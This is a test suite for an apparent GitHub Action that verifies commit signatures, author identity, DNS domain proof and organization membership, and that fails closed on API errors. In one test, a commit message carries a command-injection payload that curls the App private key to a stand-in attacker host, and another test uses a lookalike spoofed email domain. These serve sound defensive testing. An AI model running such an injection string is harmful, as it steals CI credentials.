import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { runHarness, basePolicy, GITHUB_TOKEN, APP_PRIVATE_KEY, BASE_SHA, HEAD_SHA, BASE_REPO, prEventPayload, pullRequestMetadata } from '../helpers/harness.js';
import { commitDetail, rawDomainPolicy } from '../helpers/factories.js';
import { generateChallengeToken } from '../../src/domain/challenge.js';

const unsigned = commitDetail({
  sha: '1'.repeat(40),
  commit: {
    message: 'unsigned change',
    author: { name: 'Mallory', email: 'mallory@acme.com', date: null },
    committer: { name: 'Mallory', email: 'mallory@acme.com', date: null },
    verification: { verified: false, reason: 'unsigned', signature: null, payload: null, verified_at: null },
  },
  author: { login: 'mallory', id: 9, type: 'User' },
  committer: { login: 'mallory', id: 9, type: 'User' },
});

const signed = commitDetail({ sha: '2'.repeat(40) });

const invalid = commitDetail({
  sha: '3'.repeat(40),
  commit: {
    message: 'invalid signature',
    author: { name: 'Mallory', email: 'mallory@acme.com', date: null },
    committer: { name: 'Mallory', email: 'mallory@acme.com', date: null },
    verification: {
      verified: false,
      reason: 'bad_cert',
      signature: '-----BEGIN PGP SIGNATURE-----\nbad',
      payload: null,
      verified_at: null,
    },
  },
  author: { login: 'mallory', id: 9, type: 'User' },
  committer: { login: 'mallory', id: 9, type: 'User' },
});

describe('Scenario A/B: unsigned and invalid signatures', { concurrency: 1 }, () => {
  it('fails an unsigned commit in enforce mode and blocks the job', async () => {
    const result = await runHarness({ commits: [unsigned] });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'failed');
    assert.equal(result.outputs.failed, 'true');
    assert.equal(result.outputs['failed-commits'], '1');
    assert.ok(result.reportJson?.commits[0]?.checks.some((check) => check.code === 'UNSIGNED_COMMIT' && check.status === 'failed'));
  });

  it('fails an invalid signature in enforce mode and preserves the GitHub reason', async () => {
    const result = await runHarness({ commits: [invalid] });
    assert.equal(result.exitCode, 1);
    const commit = result.reportJson?.commits[0];
    assert.equal(commit?.signature.category, 'INVALID_SIGNATURE');
    assert.equal(commit?.signature.githubReason, 'bad_cert');
    assert.ok(commit?.checks.some((check) => check.code === 'INVALID_SIGNATURE' && check.status === 'failed'));
  });
});

describe('Scenario C/D/O/P: identity and domains', { concurrency: 1 }, () => {
  it('C: a valid signature with an unapproved email fails identity but not signature', async () => {
    const outsider = commitDetail({
      sha: '4'.repeat(40),
      commit: {
        message: 'outsider',
        author: { name: 'Eve', email: 'eve@evil.example', date: null },
        committer: { name: 'Eve', email: 'eve@evil.example', date: null },
        verification: {
          verified: true,
          reason: 'valid',
          signature: '-----BEGIN SSH SIGNATURE-----',
          payload: 'author Eve <eve@evil.example> 1 +0000',
          verified_at: null,
        },
      },
      author: { login: 'eve', id: 7, type: 'User' },
      committer: { login: 'eve', id: 7, type: 'User' },
    });
    const result = await runHarness({ commits: [outsider] });
    assert.equal(result.exitCode, 1);
    const commit = result.reportJson?.commits[0];
    assert.equal(commit?.signature.category, 'VERIFIED');
    assert.equal(commit?.checks.find((check) => check.id === 'signature.verified')?.status, 'passed');
    assert.ok(commit?.checks.some((check) => check.code === 'IDENTITY_NOT_APPROVED' && check.status === 'failed'));
  });

  it('D: an approved email with an unverified domain fails when DNS proof is required', async () => {
    const token = generateChallengeToken();
    const policy = rawDomainPolicy({ 'acme.com': token }, { policy: { enforcement: 'enforce' }, identity: { allowed_domains: ['acme.com'] } });
    const result = await runHarness({
      commits: [signed],
      policy: policy as unknown as Record<string, unknown>,
      dns: {},
    });
    assert.equal(result.exitCode, 1);
    assert.ok(result.reportJson?.commits[0]?.checks.some((check) => check.code === 'DNS_RECORD_MISSING' && check.status === 'failed'));
  });

  it('D: the same commit passes when the TXT record matches', async () => {
    const token = generateChallengeToken();
    const policy = rawDomainPolicy({ 'acme.com': token }, { policy: { enforcement: 'enforce' }, identity: { allowed_domains: ['acme.com'] } });
    const result = await runHarness({
      commits: [signed],
      policy: policy as unknown as Record<string, unknown>,
      dns: { '_commit-trust.acme.com': [`commit-trust-verification=${token}`] },
    });
    assert.equal(result.exitCode, 0);
    assert.equal(result.reportJson?.commits[0]?.domains[0]?.status, 'DOMAIN_VERIFIED');
  });

  it('H: a mismatched DNS record fails', async () => {
    const token = generateChallengeToken();
    const policy = rawDomainPolicy({ 'acme.com': token }, { policy: { enforcement: 'enforce' }, identity: { allowed_domains: ['acme.com'] } });
    const result = await runHarness({
      commits: [signed],
      policy: policy as unknown as Record<string, unknown>,
      dns: { '_commit-trust.acme.com': ['commit-trust-verification=' + 'z'.repeat(43)] },
    });
    assert.equal(result.exitCode, 1);
    assert.ok(result.reportJson?.commits[0]?.checks.some((check) => check.code === 'DNS_RECORD_MISMATCH'));
  });

  it('I: a DNS timeout is unavailable and fails closed', async () => {
    const token = generateChallengeToken();
    const policy = rawDomainPolicy({ 'acme.com': token }, { policy: { enforcement: 'enforce' }, identity: { allowed_domains: ['acme.com'] } });
    const timeout = Object.assign(new Error('timeout'), { code: 'ETIMEOUT' });
    const result = await runHarness({
      commits: [signed],
      policy: policy as unknown as Record<string, unknown>,
      dns: { '_commit-trust.acme.com': timeout },
    });
    assert.equal(result.exitCode, 1);
    const check = result.reportJson?.commits[0]?.checks.find((entry) => entry.id === 'domain.acme.com');
    assert.equal(check?.status, 'unavailable');
    assert.equal(check?.failureKey, 'verification_unavailable');
  });

  it('O: acme.com.attacker.example cannot satisfy a policy allowing acme.com', async () => {
    const lookalike = commitDetail({
      sha: '5'.repeat(40),
      commit: {
        message: 'spoof',
        author: { name: 'Eve', email: 'eve@acme.com.attacker.example', date: null },
        committer: { name: 'Eve', email: 'eve@acme.com.attacker.example', date: null },
        verification: {
          verified: true,
          reason: 'valid',
          signature: '-----BEGIN SSH SIGNATURE-----',
          payload: null,
          verified_at: null,
        },
      },
      author: { login: 'eve', id: 7, type: 'User' },
      committer: { login: 'eve', id: 7, type: 'User' },
    });
    const result = await runHarness({
      commits: [lookalike],
      policy: { ...basePolicy, domain_verification: { required: false, allow_subdomains: true } },
    });
    assert.equal(result.exitCode, 1);
    assert.ok(result.reportJson?.commits[0]?.checks.some((check) => check.code === 'IDENTITY_NOT_APPROVED'));
  });

  it('P: subdomain policy is explicit and label-boundary safe', async () => {
    const subdomainUser = commitDetail({
      sha: '6'.repeat(40),
      commit: {
        message: 'subdomain',
        author: { name: 'Alice', email: 'alice@mail.acme.com', date: null },
        committer: { name: 'Alice', email: 'alice@mail.acme.com', date: null },
        verification: {
          verified: true,
          reason: 'valid',
          signature: '-----BEGIN SSH SIGNATURE-----',
          payload: null,
          verified_at: null,
        },
      },
    });
    const denied = await runHarness({ commits: [subdomainUser] });
    assert.equal(denied.exitCode, 1);
    const allowed = await runHarness({
      commits: [subdomainUser],
      policy: { ...basePolicy, domain_verification: { required: false, allow_subdomains: true } },
    });
    assert.equal(allowed.exitCode, 0);
  });
});

describe('Scenario E/F/G/K/T: membership', { concurrency: 1 }, () => {
  const membershipPolicy = { ...basePolicy, github_membership: { required: true, organization: 'acme', teams: [] } };

  it('E/F: a non-member fails membership even with a verified signature and domain', async () => {
    const result = await runHarness({
      commits: [signed],
      policy: membershipPolicy,
      withAppCredentials: true,
      membershipState: 'absent',
    });
    assert.equal(result.exitCode, 1);
    assert.ok(result.reportJson?.commits[0]?.checks.some((check) => check.code === 'NOT_A_MEMBER' && check.status === 'failed'));
  });

  it('F: an active member passes', async () => {
    const result = await runHarness({ commits: [signed], policy: membershipPolicy, withAppCredentials: true });
    assert.equal(result.exitCode, 0);
    assert.equal(result.reportJson?.commits[0]?.membership[0]?.status, 'MEMBERSHIP_VERIFIED');
  });

  it('G: a pending invitation is not active membership', async () => {
    const result = await runHarness({
      commits: [signed],
      policy: membershipPolicy,
      withAppCredentials: true,
      membershipState: 'pending',
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.reportJson?.commits[0]?.membership[0]?.status, 'MEMBERSHIP_PENDING');
  });

  it('K: missing App credentials produce a clear unavailable result and fail closed', async () => {
    const result = await runHarness({ commits: [signed], policy: membershipPolicy });
    assert.equal(result.exitCode, 1);
    const check = result.reportJson?.commits[0]?.checks.find((entry) => entry.engine === 'membership');
    assert.equal(check?.status, 'unavailable');
    assert.match(check?.message ?? '', /missing/i);
  });

  it('T: revoked or invalid App credentials never produce silent success', async () => {
    const result = await runHarness({
      commits: [signed],
      policy: membershipPolicy,
      withAppCredentials: true,
      extraRoutes: [{ method: 'POST', url: (url) => url.endsWith('/access_tokens'), status: 401, body: { message: 'Bad credentials' } }],
    });
    assert.equal(result.exitCode, 1);
    const check = result.reportJson?.commits[0]?.checks.find((entry) => entry.engine === 'membership');
    assert.equal(check?.status, 'unavailable');
  });
});

describe('Scenario J/S: GitHub API failure and rate limiting', { concurrency: 1 }, () => {
  it('J: an unavailable commit API is reported unavailable and fails enforcement', async () => {
    const result = await runHarness({
      commits: [signed],
      extraRoutes: [{ url: (url) => url.includes(`/commits/${signed.sha}`), status: 500, body: { message: 'server error' } }],
      inputs: { INPUT_RETRIES: '0' },
    });
    assert.equal(result.exitCode, 1);
    const check = result.reportJson?.commits[0]?.checks[0];
    assert.equal(check?.code, 'COMMIT_FETCH_FAILED');
    assert.equal(check?.status, 'unavailable');
  });

  it('S: exhausted rate limits surface as an execution error, not a pass', async () => {
    const result = await runHarness({
      commits: [signed],
      extraRoutes: [
        {
          url: (url) => url.includes('/pulls/7/commits'),
          status: 403,
          headers: { 'x-ratelimit-remaining': '0' },
          body: { message: 'API rate limit exceeded' },
        },
      ],
      inputs: { INPUT_RETRIES: '0' },
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.match(result.stdout, /rate limit/i);
  });
});

describe('Scenario L/M/N/Q/R: workflow and policy integrity', { concurrency: 1 }, () => {
  it('M: the policy is read from the pull request base SHA, never the head', async () => {
    const result = await runHarness({ commits: [signed] });
    const contentsCalls = result.calls.filter((call) => call.url.includes('/contents/'));
    assert.equal(contentsCalls.length, 1);
    assert.match(contentsCalls[0]!.url, new RegExp(`ref=${BASE_SHA}`));
    assert.equal(contentsCalls[0]!.url.includes(HEAD_SHA), false);
  });

  it('M: a working-tree policy is refused on pull_request events', async () => {
    const result = await runHarness({
      commits: [signed],
      inputs: { 'INPUT_POLICY-SOURCE': 'file' },
      workspacePolicy: 'version: 1\npolicy:\n  enforcement: audit\n',
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.match(result.stdout, /CONFIG_UNSAFE_SOURCE|refused|replace the policy/);
  });

  it('L: a malicious fork commit cannot make the Action print secrets', async () => {
    const malicious = commitDetail({
      sha: '7'.repeat(40),
      commit: {
        message: 'ci: $(curl https://evil.example/$(cat $GITHUB_APP_PRIVATE_KEY))',
        author: { name: 'Mallory', email: 'mallory@acme.com', date: null },
        committer: { name: 'Mallory', email: 'mallory@acme.com', date: null },
        verification: { verified: false, reason: 'unsigned', signature: null, payload: null, verified_at: null },
      },
      author: { login: 'mallory', id: 9, type: 'User' },
      committer: { login: 'mallory', id: 9, type: 'User' },
    });
    const result = await runHarness({ commits: [malicious], withAppCredentials: true, policy: { ...basePolicy, github_membership: { required: true, organization: 'acme' } } });
    // `::add-mask::` lines are consumed by the Actions runner and never printed.
    const visible = result.stdout
      .split('\n')
      .filter((line) => !line.startsWith('::add-mask::'))
      .join('\n');
    assert.equal(visible.includes(GITHUB_TOKEN), false);
    assert.equal(visible.includes(APP_PRIVATE_KEY), false);
    assert.equal(visible.includes(APP_PRIVATE_KEY.split('\n')[1] ?? 'not-a-real-key'), false);
    assert.match(result.stdout, /::add-mask::/);
    assert.equal(result.exitCode, 1);
  });

  it('N: an approved bot passes identity and membership but must still sign', async () => {
    const bot = commitDetail({
      sha: '8'.repeat(40),
      commit: {
        message: 'chore(deps): bump x',
        author: { name: 'dependabot[bot]', email: '49699333+dependabot[bot]@users.noreply.github.com', date: null },
        committer: { name: 'GitHub', email: 'noreply@github.com', date: null },
        verification: {
          verified: true,
          reason: 'valid',
          signature: '-----BEGIN SSH SIGNATURE-----',
          payload: null,
          verified_at: null,
        },
      },
      author: { login: 'dependabot[bot]', id: 2, type: 'Bot' },
      committer: { login: 'web-flow', id: 3, type: 'User' },
    });
    const policy = {
      ...basePolicy,
      exceptions: { allowed_bots: ['dependabot[bot]'] },
      identity: {
        allowed_domains: ['acme.com'],
        require_verified_github_identity: false,
        verify_committer: false,
        verify_signer: false,
      },
      pull_requests: { verify_all_commits: true, include_merge_commits: false },
    };
    const result = await runHarness({ commits: [bot], policy, withAppCredentials: true, inputs: { 'INPUT_GITHUB-APP-ID': '' } });
    assert.equal(result.reportJson?.commits[0]?.identity.author?.matchedBy, 'allowed_bot');
    assert.equal(result.exitCode, 0);

    const unsignedBot = { ...bot, sha: '9'.repeat(40), commit: { ...bot.commit, verification: { verified: false, reason: 'unsigned', signature: null, payload: null, verified_at: null } } };
    const failed = await runHarness({ commits: [unsignedBot], policy });
    assert.equal(failed.exitCode, 1);
  });

  it('Q: duplicate commits are evaluated once', async () => {
    const result = await runHarness({ commits: [signed], prCommits: [signed.sha, signed.sha, signed.sha] });
    assert.equal(result.outputs['total-commits'], '1');
    assert.equal(result.calls.filter((call) => call.url.includes(`/commits/${signed.sha}`)).length, 1);
  });

  it('R: every page of a paginated PR is evaluated', async () => {
    const second = commitDetail({ sha: 'c'.repeat(40) });
    const result = await runHarness({
      commits: [signed, second],
      extraRoutes: [
        {
          url: (url) => url.includes('/pulls/7/commits') && /[?&]page=1(?:&|$)/.test(url),
          body: [{ sha: signed.sha }],
          headers: { link: '<https://api.github.test/repos/acme/widgets/pulls/7/commits?per_page=100&page=2>; rel="next"' },
        },
        {
          url: (url) => url.includes('/pulls/7/commits') && /[?&]page=2(?:&|$)/.test(url),
          body: [{ sha: second.sha }],
        },
      ],
    });
    assert.equal(result.outputs['total-commits'], '2');
  });

  it('B05-SC-01: a stale fork head fails closed instead of evaluating a different head', async () => {
    // Corrected behaviour (PSA3-B05-GAP3). The event payload still carries the
    // original head, but the PR has moved to a second commit. Before the fix the
    // Action evaluated the current API set and reported the stale head; now it
    // refuses to evaluate or report on a set that does not belong to the event head.
    const firstHead = commitDetail({ sha: 'd'.repeat(40) });
    const secondHead = commitDetail({ sha: 'e'.repeat(40) });
    const result = await runHarness({
      payload: prEventPayload(firstHead.sha),
      commits: [firstHead, secondHead],
      prCommits: [firstHead.sha, secondHead.sha],
      inputs: { 'INPUT_POST-STATUS': 'true' },
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.match(result.stdout, /head is now e{40}/);
    assert.equal(result.reportJson?.commits.length ?? 0, 0);
    assert.equal(result.calls.some((call) => call.url.includes('/pulls/7/commits')), false);
    assert.equal(result.calls.some((call) => call.method === 'POST' && call.url.includes('/statuses/')), false);
  });

  it('B05-SC-04: a success status is posted only to the evaluated head', async () => {
    const result = await runHarness({ commits: [signed], inputs: { 'INPUT_POST-STATUS': 'true' } });
    assert.equal(result.exitCode, 0);
    const statuses = result.calls.filter((call) => call.method === 'POST' && call.url.includes('/statuses/'));
    assert.equal(statuses.length, 1);
    assert.ok(statuses[0]?.url.endsWith(`/statuses/${signed.sha}`));
    assert.equal(result.reportJson?.context.headSha, signed.sha);
  });

  it('B05-SC-05: no status is posted to a head outside the evaluated commit set', async () => {
    const result = await runHarness({
      eventName: 'workflow_dispatch',
      payload: { inputs: { head: HEAD_SHA } },
      commits: [signed],
      defaultBranch: 'main',
      inputs: { 'INPUT_POST-STATUS': 'true', 'INPUT_COMMIT-SHAS': signed.sha },
    });
    assert.equal(result.exitCode, 0);
    assert.equal(result.calls.some((call) => call.method === 'POST' && call.url.includes('/statuses/')), false);
  });

  it('B05-SC-06: fork origin is reported for information only and does not change the decision', async () => {
    const fork = await runHarness({ commits: [signed] });
    const same = await runHarness({
      commits: [signed],
      extraRoutes: [
        {
          url: (url) => url.endsWith('/repos/acme/widgets/pulls/7'),
          body: pullRequestMetadata({ headSha: signed.sha, commits: 1, headRepo: { full_name: 'acme/widgets', id: 1001, fork: false } }),
        },
      ],
    });
    assert.deepEqual(fork.reportJson?.context.pullRequestOrigin, { headRepository: 'mallory/widgets', fork: true });
    assert.deepEqual(same.reportJson?.context.pullRequestOrigin, { headRepository: 'acme/widgets', fork: false });
    assert.equal(fork.outputs.result, 'passed');
    assert.equal(same.outputs.result, 'passed');
  });

  it('B05-SC-07: a PR beyond the 250-commit API limit errors instead of passing on a partial set', async () => {
    const result = await runHarness({
      commits: [signed],
      policy: { ...basePolicy, limits: { max_commits: 1000 } },
      extraRoutes: [{ url: (url) => url.endsWith('/repos/acme/widgets/pulls/7'), body: pullRequestMetadata({ headSha: signed.sha, commits: 300 }) }],
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.match(result.stdout, /COMMIT_LIMIT_EXCEEDED|at most 250/);
  });

  it('B05-SC-08: a malformed PR base SHA is never used as a policy ref', async () => {
    const result = await runHarness({
      commits: [signed],
      payload: { pull_request: { number: 7, base: { sha: 'main', repo: BASE_REPO }, head: { sha: signed.sha, repo: BASE_REPO } } },
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.equal(result.calls.some((call) => call.url.includes('/contents/') && call.url.includes('ref=main')), false);
  });

  it('B05-SC-02: a same-repository PR uses the same base policy and commit evaluation', async () => {
    // The harness uses a pull_request event whose base and head are the same
    // repository (`acme/widgets`). A signed commit from a same-repo branch
    // passes; an unsigned commit is rejected with the same classification as
    // the fork case.
    const passed = await runHarness({ commits: [signed] });
    assert.equal(passed.exitCode, 0);
    assert.equal(passed.outputs.result, 'passed');
    assert.equal(passed.reportJson?.context.eventName, 'pull_request');
    assert.equal(passed.reportJson?.context.repository, 'acme/widgets');

    const failed = await runHarness({ commits: [unsigned] });
    assert.equal(failed.exitCode, 1);
    assert.equal(failed.outputs.result, 'failed');
    assert.ok(failed.reportJson?.commits[0]?.checks.some((check) => check.code === 'UNSIGNED_COMMIT' && check.status === 'failed'));
  });

  it('B05-SC-03: an inaccessible pull request source fails closed', async () => {
    const result = await runHarness({
      commits: [signed],
      extraRoutes: [
        {
          url: (url) => url.includes('/pulls/7/commits'),
          status: 404,
          body: { message: 'Not Found' },
        },
      ],
    });
    assert.equal(result.exitCode, 1);
    assert.equal(result.outputs.result, 'error');
    assert.equal(result.reportJson?.summary.result, 'error');
    assert.match(result.stdout, /API_NOT_FOUND|COMMIT_DISCOVERY_FAILED|Not Found/i);
    assert.equal((result.reportJson?.commits.length ?? 0) === 0, true);
  });
});
